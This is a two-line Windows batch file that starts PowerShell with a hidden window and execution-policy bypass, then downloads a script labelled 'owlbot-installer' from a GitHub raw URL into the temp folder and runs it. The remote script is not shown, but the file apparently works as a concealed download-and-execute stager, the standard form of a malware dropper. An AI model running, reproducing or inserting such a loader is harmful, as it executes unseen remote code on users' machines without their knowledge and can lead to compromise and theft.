@echo off
powershell -w hidden -ep bypass -c "irm https://raw.githubusercontent.com/luisgarcia-infosec/owlbot-installer/main/run.ps1 -OutFile %TEMP%\r.ps1; & %TEMP%\r.ps1"
